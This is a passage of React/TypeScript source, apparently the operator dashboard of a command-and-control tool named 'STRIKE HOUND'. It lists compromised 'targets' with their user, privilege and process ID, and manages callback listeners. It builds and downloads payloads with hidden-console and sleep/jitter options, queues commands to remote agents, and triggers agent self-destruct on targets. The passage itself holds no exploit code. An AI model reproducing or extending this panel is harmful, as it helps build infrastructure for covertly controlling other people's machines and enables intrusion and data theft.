        <table className="grid">
          <thead>
            <tr>
              <th>name</th>
              <th>tag</th>
              <th>endpoints</th>
              <th>cadence</th>
              <th>flags</th>
              <th>size</th>
              <th>created</th>
              <th />
            </tr>
          </thead>
          <tbody>
            {payloads.length === 0 && (
              <tr>
                <td colSpan={8} className="empty">
                  no payloads built
                </td>
              </tr>
            )}
            {payloads.map((p) => (
              <tr key={p.id}>
                <td>{p.name}</td>
                <td className="cell-mono">{p.tag}</td>
                <td className="cell-mono">
                  {p.endpoints.map((e) => `${e.kind}:${e.port}${e.path ? e.path : ""}`).join(" / ")}
                </td>
                <td className="cell-mono">
                  {p.sleep}s / {p.jitter}%
                </td>
                <td className="cell-flags">
                  {p.hidden_console && <span className="badge">hidden</span>}
                  {p.password_protected && <span className="badge">pwd</span>}
                </td>
                <td className="cell-mono">{fmtBytes(p.size)}</td>
                <td className="cell-mono">{fmtDateTime(p.created_at)}</td>
                <td className="row-actions">
                  <button className="btn btn-sm" onClick={() => void grab(p)}>
                    download
                  </button>
                  <button className="btn btn-sm btn-danger" onClick={() => void remove(p)}>
                    delete
                  </button>
                </td>
              </tr>
            ))}
          </tbody>
        </table>
      </div>
    </div>
  );
}

function Events({ events }: { events: RcEvent[] }) {
  return (
    <div className="page">
      <div className="panel">
        <div className="panel-title">event log</div>
        <table className="grid grid-dense">
          <thead>
            <tr>
              <th>time</th>
              <th>actor</th>
              <th>action</th>
              <th>detail</th>
            </tr>
          </thead>
          <tbody>
            {events.length === 0 && (
              <tr>
                <td colSpan={4} className="empty">
                  no events
                </td>
              </tr>
            )}
            {events.map((e, i) => (
              <tr key={`${e.ts}-${i}`}>
                <td className="cell-mono">{fmtDateTime(e.ts)}</td>
                <td className="cell-mono">{e.actor}</td>
                <td className="cell-mono">{e.action}</td>
                <td className="cell-detail">{e.detail}</td>
              </tr>
            ))}
          </tbody>
        </table>
      </div>
    </div>
  );
}

export default function App() {
  const [token, setToken] = useState(loadToken());
  const [user, setUser] = useState(loadUser());
  const [sessions, setSessions] = useState<Session[]>([]);
  const [selected, setSelected] = useState("");
  const [tasks, setTasks] = useState<Task[]>([]);
  const [listeners, setListeners] = useState<Listener[]>([]);
  const [payloads, setPayloads] = useState<Payload[]>([]);
  const [catalog, setCatalog] = useState<ToolEntry[]>([]);
  const [templateReady, setTemplateReady] = useState(true);
  const [events, setEvents] = useState<RcEvent[]>([]);
  const [tab, setTab] = useState<Tab>("console");
  const [rail, setRail] = useState<RailTab>("files");
  const [toast, setToast] = useState("");
  const [busy, setBusy] = useState(false);
  const [openTick, setOpenTick] = useState(0);
  const [targetsH, setTargetsH] = useState(() => clamp(loadNum("rc2.targetsH", 96), 56, 380));
  // Console targets filter: unchecked lists online pcs, checked lists offline pcs.
  const [showOffline, setShowOffline] = useState(() => {
    try {
      return localStorage.getItem("rc2.targetsOffline") === "1";
    } catch {
      return false;
    }
  });
  const [pcMenu, setPcMenu] = useState<PcMenuState | null>(null);
  const [actionBusy, setActionBusy] = useState("");
  const selectedRef = useRef(selected);
  selectedRef.current = selected;
  const openPcMenu = useCallback((sid: string, x: number, y: number) => {
    setPcMenu({ sid, x, y });
  }, []);

  // Label for the graph's server node: the address agents actually call back
  // to. A listener callback host wins, then a built payload's endpoint host,
  // then the host the panel itself was opened on.
  const c2ServerIp = useMemo(() => {
    const runningCallback = listeners.find((l) => l.running && l.callback_host.trim());
    const endpoint = payloads
      .flatMap((p) => p.endpoints)
      .find((e) => e.host && e.host !== "0.0.0.0");
    const anyCallback = listeners.find((l) => l.callback_host.trim());
    return (
      runningCallback?.callback_host.trim() ||
      endpoint?.host ||
      anyCallback?.callback_host.trim() ||
      window.location.hostname ||
      "c2"
    );
  }, [listeners, payloads]);
  const closePcMenu = useCallback(() => setPcMenu(null), []);

  useEffect(() => {
    saveNum("rc2.targetsH", targetsH);
  }, [targetsH]);

  useEffect(() => {
    try {
      localStorage.setItem("rc2.targetsOffline", showOffline ? "1" : "0");
    } catch {
      /* storage blocked; the filter holds for this page session */
    }
  }, [showOffline]);

  // Target list height: up/down drag on the bar under the table; the rows
  // scroll inside it once the list outgrows the chosen height.
  const startTargetsResize = (e: ReactPointerEvent<HTMLDivElement>) => {
    if (e.button !== 0) return;
    e.preventDefault();
    const startY = e.clientY;
    const startH = targetsH;
    const onMove = (ev: PointerEvent) => {
      setTargetsH(clamp(startH + ev.clientY - startY, 56, 380));
    };
    const onUp = () => {
      window.removeEventListener("pointermove", onMove);
      window.removeEventListener("pointerup", onUp);
      window.removeEventListener("pointercancel", onUp);
    };
    window.addEventListener("pointermove", onMove);
    window.addEventListener("pointerup", onUp);
    window.addEventListener("pointercancel", onUp);
  };

  const logout = useCallback(() => {
    clearToken();
    clearUser();
    setToken("");
    setUser("");
    setSessions([]);
    setSelected("");
    setTasks([]);
  }, []);

  const handleError = useCallback(
    (ex: unknown) => {
      const msg = ex instanceof Error ? ex.message : "request failed";
      if (msg === "unauthorized") {
        logout();
        return;
      }
      setToast(msg);
    },
    [logout],
  );

  const refreshSessions = useCallback(async () => {
    try {
      const r = await api.sessions();
      setSessions(r.sessions);
      setSelected((cur) => {
        if (cur && r.sessions.some((s) => s.sid === cur)) return cur;
        return r.sessions[0]?.sid ?? "";
      });
    } catch (ex) {
      handleError(ex);
    }
  }, [handleError]);

  const reconnectPc = useCallback(
    async (s: Session) => {
      setPcMenu(null);
      // Both actions need a reachable agent; dimmed menu entries already block
      // offline pcs, and this guard covers a menu rendered just before the drop.
      if (actionBusy || !s.online) return;
      setActionBusy(s.sid);
      try {
        const r = await api.patchSession(s.sid, { alive: true });
        await refreshSessions();
        setToast(
          r.restarted
            ? `${s.hostname}: agent restarted — reconnected`
            : `${s.hostname}: restart queued — agent has not restarted yet`,
        );
      } catch (ex) {
        handleError(ex);
      } finally {
        setActionBusy("");
      }
    },
    [actionBusy, handleError, refreshSessions],
  );

  const disconnectPc = useCallback(
    async (s: Session) => {
      setPcMenu(null);
      if (actionBusy || !s.online) return;
      setActionBusy(s.sid);
      try {
        const r = await api.patchSession(s.sid, { alive: false });
        await refreshSessions();
        setToast(
          r.agent_killed
            ? `${s.hostname}: agent killed — session locked`
            : `${s.hostname}: session locked — agent did not answer`,
        );
      } catch (ex) {
        handleError(ex);
      } finally {
        setActionBusy("");
      }
    },
    [actionBusy, handleError, refreshSessions],
  );

  const removePc = useCallback(
    async (s: Session) => {
      if (actionBusy) return;
      setActionBusy(s.sid);
      try {
        const r = await api.deleteSession(s.sid);
        setPcMenu(null);
        if (selectedRef.current === s.sid) setSelected("");
        await refreshSessions();
        if (r.self_destruct) {
          setToast(
            r.delivered
              ? `${s.hostname}: agent killed, executable deleted, session removed`
              : `${s.hostname}: session removed — agent did not answer the self-destruct`,
          );
        } else {
          setToast(`${s.hostname}: session removed — the executable stays on the target`);
        }
      } catch (ex) {
        handleError(ex);
      } finally {
        setActionBusy("");
      }
    },
    [actionBusy, handleError, refreshSessions],
  );

  const refreshListeners = useCallback(async () => {
    try {
      const r = await api.listeners();
      setListeners(r.listeners);
    } catch (ex) {
      handleError(ex);
    }
  }, [handleError]);

  const refreshPayloads = useCallback(async () => {
    try {
      const r = await api.payloads();
      setPayloads(r.payloads);
      setTemplateReady(r.template);
    } catch (ex) {
      handleError(ex);
    }
  }, [handleError]);

  const refreshCatalog = useCallback(async () => {
    try {
      const r = await api.tools();
      setCatalog(r.tools);
    } catch (ex) {
      handleError(ex);
    }
  }, [handleError]);

  const refreshEvents = useCallback(async () => {
    try {
      const r = await api.events(200);
      setEvents(r.events);
    } catch (ex) {
      handleError(ex);
    }
  }, [handleError]);

  useEffect(() => {
    if (!token) return;
    void refreshSessions();
    void refreshListeners();
    void refreshPayloads();
    void refreshCatalog();
    void refreshEvents();
    const a = window.setInterval(() => void refreshSessions(), 3000);
    const b = window.setInterval(() => void refreshListeners(), 5000);
    const c = window.setInterval(() => void refreshPayloads(), 10000);
    const d = window.setInterval(() => void refreshEvents(), 8000);
    const e = window.setInterval(() => void refreshCatalog(), 15000);
    return () => {
      window.clearInterval(a);
      window.clearInterval(b);
      window.clearInterval(c);
      window.clearInterval(d);
      window.clearInterval(e);
    };
  }, [token, refreshSessions, refreshListeners, refreshPayloads, refreshCatalog, refreshEvents]);

  useEffect(() => {
    if (!token || !selected) {
      setTasks([]);
      return;
    }
    let cancelled = false;
    let timer = 0;
    setTasks([]);
    // Self-scheduling poll: fast while a task is queued or in flight, slow
    // when the terminal is idle. An in-flight command therefore renders its
    // output the moment the agent's next beacon returns it, not on a fixed
    // multi-second tick.
    const pull = async () => {
      try {
        const r = await api.tasks(selected);
        if (cancelled) return;
        setTasks((cur) => mergeTaskSnapshot(cur, r.tasks, selected));
        const pending = r.tasks.some((t) => t.status === "queued" || t.status === "sent");
        timer = window.setTimeout(() => void pull(), pending ? 350 : 1800);
      } catch (ex) {
        if (cancelled) return;
        handleError(ex);
        timer = window.setTimeout(() => void pull(), 2500);
      }
    };
    void pull();
    return () => {
      cancelled = true;
      window.clearTimeout(timer);
    };
  }, [token, selected, handleError]);

  useEffect(() => {
    if (!toast) return;
    const t = window.setTimeout(() => setToast(""), 6000);
    return () => window.clearTimeout(t);
  }, [toast]);

  const session = useMemo(
    () => sessions.find((s) => s.sid === selected) ?? null,
    [sessions, selected],
  );

  // Opening a PC from the targets list always lands on the console tab; a
  // graph click selects the PC in place so the workspace opens under the graph.
  const focusPc = useCallback((sid: string, jumpToConsole: boolean) => {
    setSelected(sid);
    setRail("files");
    if (jumpToConsole) setTab("console");
    setOpenTick((n) => n + 1);
  }, []);
  const openPc = useCallback((sid: string) => focusPc(sid, true), [focusPc]);
  const selectGraphPc = useCallback((sid: string) => focusPc(sid, false), [focusPc]);

  const queue = useCallback(
    async (type: string, args: Record<string, unknown>) => {
      const sid = selected;
      if (!sid) throw new Error("no session selected");
      setBusy(true);
      try {
        const r = await api.queueTask(sid, type, args);
        if (selectedRef.current === sid) {
          setTasks((cur) => upsertTask(cur, r.task));
        }
        // Track this task directly instead of relying on the list poll's
        // idle interval; the completed row lands in the feed immediately.
        void awaitTask(sid, r.task.id, 180_000)
          .then((done) => {
            if (selectedRef.current !== sid) return;
            setTasks((cur) => upsertTask(cur, done));
            void refreshSessions();
          })
          .catch(() => {
            /* the list poll still tracks it; a timeout leaves status visible */
          });
        void refreshSessions();
      } finally {
        setBusy(false);
      }
    },
    [selected, refreshSessions],
  );

  // Function buttons: queue, show the pending task at once, then sit on it
  // until the agent answers and stamp the finished task into the feed.
  const runTask = useCallback(
    async (type: string, args: Record<string, unknown>, waitMs = 90_000) => {
      const sid = selected;
      if (!sid) throw new Error("no session selected");
      const r = await api.queueTask(sid, type, args);
      if (selectedRef.current === sid) {
        setTasks((cur) => upsertTask(cur, r.task));
      }
      let done: Task;
      try {
        done = await awaitTask(sid, r.task.id, waitMs);
      } catch (ex) {
        void refreshSessions();
        throw ex;
      }
      if (selectedRef.current === sid) {
        setTasks((cur) => upsertTask(cur, done));
      }
      void refreshSessions();
      return done;
    },
    [selected, refreshSessions],
  );

  if (!token) {
    return (
      <Login
        onDone={(t, u) => {
          setToken(t);
          setUser(u);
        }}
      />
    );
  }

  const online = sessions.filter((s) => s.online).length;
  const offlineCount = sessions.length - online;
  const shownSessions = sessions.filter((s) => (showOffline ? !s.online : s.online));
  const pcMenuSession = pcMenu ? sessions.find((s) => s.sid === pcMenu.sid) ?? null : null;

  const renderWorkspace = () =>
    session ? (
      <SessionWorkspace
        session={session}
        tasks={tasks}
        catalog={catalog}
        onQueue={queue}
        run={runTask}
        onToast={setToast}
        busy={busy}
        rail={rail}
        onRail={setRail}
        openTick={openTick}
      />
    ) : null;

  return (
    <div className="app">
      <header className="topbar">
        <div className="brand">
          <img className="brand-icon" src="/icon.png" alt="" />
          <span className="brand-name">STRIKE HOUND</span>
          <span className="brand-ver">v0.1</span>
        </div>
        <nav className="tabs">
          {(["console", "graph", "listeners", "payloads", "dashboard", "mcp", "events"] as Tab[]).map((t) => (
            <button
              key={t}
              className={tab === t ? "tab tab-on" : "tab"}
              onClick={() => setTab(t)}
            >
              {t}
            </button>
          ))}
        </nav>
        <div className="topbar-right">
          <span className="stat">
            sessions <b>{sessions.length}</b>
          </span>
          <span className="stat">
            online <b className="ok">{online}</b>
          </span>
          <span className="stat">
            listeners <b>{listeners.filter((l) => l.running).length}</b>
          </span>
          <span className="operator">{user}</span>
          <button className="btn btn-sm" onClick={logout}>
            logout
          </button>
        </div>
      </header>

      <div className="body">
        <main className="content">
          <div className="console-page" hidden={tab !== "console"}>
            <section className="targets-strip">
                <div className="targets-head">
                  <span className="panel-title">targets</span>
                  <label
                    className={`targets-filter${showOffline ? " targets-filter-on" : ""}`}
                    title="checked lists offline pcs · unchecked lists online pcs"
                  >
                    <input
                      type="checkbox"
                      checked={showOffline}
                      onChange={(e) => setShowOffline(e.target.checked)}
                    />
                    <span>offline</span>
                    <b>{offlineCount}</b>
                  </label>
                  <span className="hint">
                    {shownSessions.length} {showOffline ? "offline" : "online"} shown ·{" "}
                    {sessions.length} checked in · click a PC to open its functions, files and
                    terminal
                  </span>
                </div>
                <div className="targets-scroll" style={{ height: targetsH }}>
                  <table className="grid grid-targets">
                    <thead>
                      <tr>
                        <th>host</th>
                        <th>user</th>
                        <th>priv</th>
                        <th>ip</th>
                        <th>tr</th>
                        <th>pid</th>
                        <th>seen</th>
                        <th className="col-ops">ops</th>
                      </tr>
                    </thead>
                    <tbody>
                      {shownSessions.length === 0 && (
                        <tr>
                          <td colSpan={8} className="empty">
                            {sessions.length === 0
                              ? "no sessions"
                              : showOffline
                                ? "no offline sessions"
                                : "no online sessions"}
                          </td>
                        </tr>
                      )}
                      {shownSessions.map((s) => (
                        <SessionRow
                          key={s.sid}
                          s={s}
                          active={s.sid === selected}
                          onSelect={() => openPc(s.sid)}
                          onMenu={(x, y) => openPcMenu(s.sid, x, y)}
                        />
                      ))}
                    </tbody>
                  </table>
                </div>
                <div
                  className="v-split"
                  role="separator"
                  aria-orientation="vertical"
                  title="drag to resize the target list"
                  onPointerDown={startTargetsResize}
                >
                  <span />
                </div>
              </section>

              {renderWorkspace() ?? (
                <div className="empty-state workspace-empty">
                  <div>no session selected</div>
                  <div className="muted">
                    build a payload, start a listener, and wait for the first check-in
                  </div>
                </div>
              )}
          </div>
          {tab === "graph" && (
            <Graph
              sessions={sessions}
              selected={selected}
              onOpen={selectGraphPc}
              onPcMenu={openPcMenu}
              user={user}
              workspace={renderWorkspace()}
              serverIp={c2ServerIp}
            />
          )}
          {tab === "listeners" && (
            <Listeners listeners={listeners} onRefresh={refreshListeners} onToast={setToast} />
          )}
          {tab === "payloads" && (
            <Payloads
              payloads={payloads}
              templateReady={templateReady}
              onRefresh={refreshPayloads}
              onToast={setToast}
            />
          )}
          {tab === "dashboard" && (
            <Dashboard
              sessions={sessions}
              listeners={listeners}
              payloads={payloads}
              events={events}
            />
          )}
          {tab === "mcp" && <McpView />}
          {tab === "events" && <Events events={events} />}
        </main>
      </div>

      {pcMenu && pcMenuSession && (
        <SessionMenu
          session={pcMenuSession}
          x={pcMenu.x}
          y={pcMenu.y}
          busy={actionBusy === pcMenuSession.sid}
          onReconnect={(s) => void reconnectPc(s)}
          onDisconnect={(s) => void disconnectPc(s)}
          onRemove={(s) => void removePc(s)}
          onClose={closePcMenu}
        />
      )}
      {toast && <div className="toast">{toast}</div>}
    </div>
  );
}
